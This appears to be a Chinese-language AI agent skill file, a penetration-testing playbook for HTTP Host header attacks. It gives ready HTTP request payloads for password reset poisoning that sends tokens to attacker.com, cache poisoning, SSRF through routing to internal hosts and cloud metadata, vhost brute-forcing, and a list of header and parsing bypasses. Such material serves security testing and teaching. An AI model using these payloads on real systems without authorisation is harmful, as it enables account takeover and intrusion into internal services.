---
name: http-host-header-attacks
description: >-
  HTTP Host 头注入与路由滥用手册。当应用信任 Host 头以生成 URL、路由请求或进行访问控制时使用
  ——可导致密码重置投毒、Web 缓存投毒、通过路由的 SSRF 以及虚拟主机绕过。
---

# SKILL：HTTP Host 头攻击 — 注入与路由滥用

> **AI 加载指令**：涵盖用于密码重置投毒、缓存投毒、通过路由的 SSRF 以及虚拟主机绕过的 Host 头注入。包含针对 Host 校验的绕过技术以及特定框架的行为。基础模型通常遗漏双 Host 技巧、绝对 URI 覆盖以及连接状态攻击。

## 0. 相关路由

- [web-cache-deception](../web-cache-deception/SKILL.md) — 当 Host 注入与缓存行为结合时
- [ssrf-server-side-request-forgery](../ssrf-server-side-request-forgery/SKILL.md) — 当 Host 头将请求路由到内部服务时
- [open-redirect](../open-redirect/SKILL.md) — 当 Host 注入导致重定向到攻击者域时
- [waf-bypass-techniques](../waf-bypass-techniques/SKILL.md) — 当 Host 操纵有助于绕过 WAF 路由时
- [request-smuggling](../request-smuggling/SKILL.md) — 当请求走私使 Host 头操纵能越过前端校验时
- [subdomain-takeover](../subdomain-takeover/SKILL.md) — 当 Host 路由暴露可通过子域名解析的内部 vhost 时

---

## 1. 攻击面

Web 应用与基础设施会将 Host 头用于：

| 用途 | 利用 |
|---|---|
| URL 生成（密码重置链接、邮件链接） | 注入攻击者域 → 用户点击指向攻击者的链接 |
| 虚拟主机路由 | 伪造 Host → 访问内部/管理 vhost |
| 缓存键组成部分 | 注入不同 Host → 为所有用户投毒缓存 |
| 反向代理路由 | Host 决定后端 → 向内网服务发起 SSRF |
| 访问控制决策 | 可绕过基于 Host 的 ACL |
| 规范 URL / SEO 重定向 | Host 注入 → 开放重定向 |

---

## 2. 密码重置投毒

最常见且影响最大的 Host 头攻击。

### 工作原理

```
1. Attacker requests password reset for victim@target.com
2. Attacker modifies Host header in the reset request:
   POST /forgot-password HTTP/1.1
   Host: attacker.com    ← injected
   
   email=victim@target.com

3. Server generates reset link using Host header value:
   "Click here to reset: https://attacker.com/reset?token=SECRET_TOKEN"

4. Victim receives email, clicks link → token sent to attacker
5. Attacker uses token on real target.com to reset password
```

### 测试

```http
POST /forgot-password HTTP/1.1
Host: attacker-collaborator.burpcollaborator.net
Content-Type: application/x-www-form-urlencoded

email=victim@target.com
```

检查 Burp Collaborator 是否收到携带重置 token 的入站 HTTP 请求。

### 变体

- 某些应用会拼接：`Host: target.com.attacker.com` → 链接变为 `https://target.com.attacker.com/reset?token=xxx`
- 某些应用仅使用端口部分：`Host: target.com:@attacker.com` → 在某些 URL 解析器中被解析为 `attacker.com`

---

## 3. 通过 HOST 进行 WEB 缓存投毒

```
1. Attacker sends:
   GET / HTTP/1.1
   Host: attacker.com

2. If cache keys on URL path but NOT on Host header:
   → Response cached with attacker.com in generated links/content

3. Subsequent users requesting GET / receive the poisoned response
   → Links point to attacker.com, scripts load from attacker.com
```

**关键要求**：缓存键中不能包含 Host 头，但应用必须在响应体中使用 Host。

测试方法：发送两个 Host 值不同的请求，检查第二个请求的响应中是否出现第一个请求的 Host。

---

## 4. 通过 HOST 路由进行 SSRF

当反向代理使用 Host 头将请求路由到后端时：

```
GET /api/internal HTTP/1.1
Host: internal-admin-panel.local

→ Reverse proxy routes request to internal-admin-panel.local
→ Attacker accesses internal service
```

常见于：
- Nginx `proxy_pass` 基于 `$host`
- 带虚拟主机路由的 Apache `ProxyPass`
- Kubernetes Ingress 控制器
- 云负载均衡器

---

## 5. 虚拟主机绕过

许多服务器通过虚拟主机在同一 IP 上托管多个应用：

```
Target:  Host: www.target.com  → public site
Hidden:  Host: admin.target.com → admin panel (not in public DNS)
Hidden:  Host: staging.target.com → staging environment
Hidden:  Host: localhost → server status page
```

### 发现

```
1. Brute-force Host header with common vhost names:
   ffuf -u http://TARGET_IP -H "Host: FUZZ.target.com" -w vhosts.txt

2. Try special values:
   Host: localhost
   Host: 127.0.0.1
   Host: admin
   Host: internal
   Host: intranet

3. Compare response size/content to identify different vhosts
```

---

## 6. 当 HOST 经过校验时的绕过技术

### 6.1 覆盖请求头

许多框架/代理优先信任以下请求头而非 Host 头：

| 请求头 | 信任它的框架 |
|---|---|
| `X-Forwarded-Host` | Symfony、Laravel、Django（当 `USE_X_FORWARDED_HOST=True` 时）、Rails（位于代理后） |
| `X-Host` | 某些自定义代理配置 |
| `X-Original-URL` | 启用 URL Rewrite 模块的 IIS |
| `X-Rewrite-URL` | 启用 URL Rewrite 模块的 IIS |
| `Forwarded: host=attacker.com` | 符合 RFC 7239 的代理 |
| `X-Forwarded-Server` | Apache mod_proxy |

同时测试所有这些：

```http
GET /forgot-password HTTP/1.1
Host: target.com
X-Forwarded-Host: attacker.com
X-Host: attacker.com
X-Original-URL: /forgot-password
Forwarded: host=attacker.com
```

### 6.2 请求行中的绝对 URL

```http
GET http://attacker.com/path HTTP/1.1
Host: target.com
```

根据 HTTP/1.1 规范（RFC 7230）：如果请求行包含绝对 URI，则 Host 头 SHOULD 被忽略。有些服务器遵守这一点，有些则不然——代理与后端之间的不一致便构成了漏洞。

### 6.3 双 Host 头

```http
GET /path HTTP/1.1
Host: target.com
Host: attacker.com
```

行为因实现而异：
- 某些代理校验第一个 Host，应用使用第二个
- 某些服务器将其拼接：`target.com, attacker.com`
- RFC 规定：若两者不同则返回 400。大多数服务器并不这样做。

### 6.4 带端口 / 凭据的 Host

```http
Host: target.com:@attacker.com
Host: target.com:evil.com
Host: target.com#@attacker.com
Host: attacker.com%23@target.com
```

当存在凭据（`@`）或片段（`#`）时，URL 解析器提取“host”部分的方式可能不同。

### 6.5 尾随点

```http
Host: target.com.
```

DNS 将 `target.com.` 与 `target.com` 视为相同（尾随点表示 FQDN）。但 Host 校验可能不会去掉尾随点 → 字符串比较时 `target.com. ≠ target.com` → 绕过白名单。

### 6.6 制表符 / 空格注入

```http
Host: target.com\tattacker.com
Host: target.com attacker.com
```

某些解析器按空白字符拆分；服务器可能使用 `attacker.com` 部分，而校验检查的是 `target.com` 部分。

### 6.7 包裹 / 包围值

```http
Host: "attacker.com"
Host: <attacker.com>
```

用引号或尖括号包裹的值可能被应用去除，但校验器不会。

---

## 7. 特定框架行为

| 框架 | Host 来源 | 陷阱 |
|---|---|---|
| **PHP** | `$_SERVER['HTTP_HOST']`（原始请求头，可直接注入） | `SERVER_NAME` 只有在 `UseCanonicalName On` 时才更安全 |
| **Django** | `HttpRequest.get_host()` 会先检查 X-Forwarded-Host（若启用） | `USE_X_FORWARDED_HOST=True` 会绕过 `ALLOWED_HOSTS` |
| **Rails** | 来自 Host 头的 `request.host`；在代理后信任 `X-Forwarded-Host` | Rails 6+ 的 `HostAuthorization` 中间件可缓解 |
| **Node/Express** | `req.hostname` / `req.headers.host`；启用 `trust proxy` 时使用 X-Forwarded-Host | 无内置 host 校验 |

---

## 8. 连接状态攻击

利用 HTTP keep-alive 的高级变体：

```
Connection 1:
  Request 1: GET / HTTP/1.1    ← Valid Host: target.com
              Host: target.com     → Proxy validates, forwards, keeps connection open

  Request 2: GET /admin HTTP/1.1  ← Evil Host on SAME connection
              Host: evil.com       → Some proxies skip validation on subsequent requests
                                     (they validated the connection on first request)
```

这对只在 keep-alive 连接的第一个请求上执行 Host 校验的代理有效。

### 测试

```
1. Use Burp Repeater with "Connection: keep-alive"
2. Send normal request first
3. On same connection, send request with manipulated Host
4. Check if second request is processed differently
```

---

## 9. HOST 头攻击决策树

```
Application uses Host header in responses/behavior?
│
├── Test direct Host injection
│   ├── Change Host to attacker domain → reflected in response?
│   │   ├── YES → Check impact:
│   │   │   ├── In password reset emails? → PASSWORD RESET POISONING
│   │   │   ├── In cached responses? → WEB CACHE POISONING
│   │   │   ├── In redirects? → OPEN REDIRECT
│   │   │   └── In script/link URLs? → XSS VIA HOST
│   │   └── NO (400/403/different response) → Host is validated
│   │
│   └── Host validated? Try bypasses:
│       ├── X-Forwarded-Host header
│       ├── X-Host / X-Original-URL / Forwarded header
│       ├── Absolute URL in request line
│       ├── Double Host header
│       ├── Host: target.com:@attacker.com (URL parser confusion)
│       ├── Host: target.com. (trailing dot)
│       ├── Tab/space injection in Host value
│       └── Connection-state attack (valid first request, evil second)
│
├── Test virtual host enumeration
│   ├── Brute-force Host values against target IP
│   ├── Try: localhost, admin, staging, internal, intranet
│   └── Compare response sizes for different Host values
│
├── Test SSRF via Host routing
│   ├── Host: 127.0.0.1 → internal service?
│   ├── Host: internal-hostname.local → internal routing?
│   └── Host: 169.254.169.254 → cloud metadata?
│
└── No Host-based behavior found
    └── Check if app uses Host in server-side operations
        (email generation, webhook URLs, API callbacks)
```

---

## 10. 技巧提示 — AI 模型常遗漏的点

1. **密码重置投毒不要求受害者已登录**——你发起重置请求，受害者只需点击链接。token 就会落到你的服务器上。
2. **X-Forwarded-Host 是最常被遗漏的绕过方式**：大多数 Host 校验检查 `Host` 头，但在代理之后框架会在不提示的情况下优先使用 `X-Forwarded-Host`。
3. **双 Host 头在协议上合法但行为未定义**：RFC 规定以 400 拒绝，但几乎没有服务器真正这样做。代理与应用之间的不一致就是漏洞所在。
4. **根据 RFC，绝对 URI 会覆盖 Host**：`GET http://evil.com/path HTTP/1.1\nHost: target.com`——规范规定使用请求行中的 URI。但并非所有实现都认同。
5. **通过 Host 进行缓存投毒要求缓存键中排除 Host**：大多数 CDN 会将 Host 包含在缓存键中，但自定义的 Varnish/Nginx 缓存可能不会。还可测试将 `X-Forwarded-Host` 作为缓存键区分项。
6. **连接状态攻击很少被测试**：自动化扫描器不会测试 keep-alive 行为。通过 Burp Repeater 的连接复用手动测试至关重要。
7. **DNS rebinding + Host 攻击**：如果你控制 DNS，将自己的域名指向目标 IP → 你的域名解析到他们的服务器 → Host 头显示你的域名，但请求却到达他们的服务器。可用于绕过基于 IP 的访问控制。
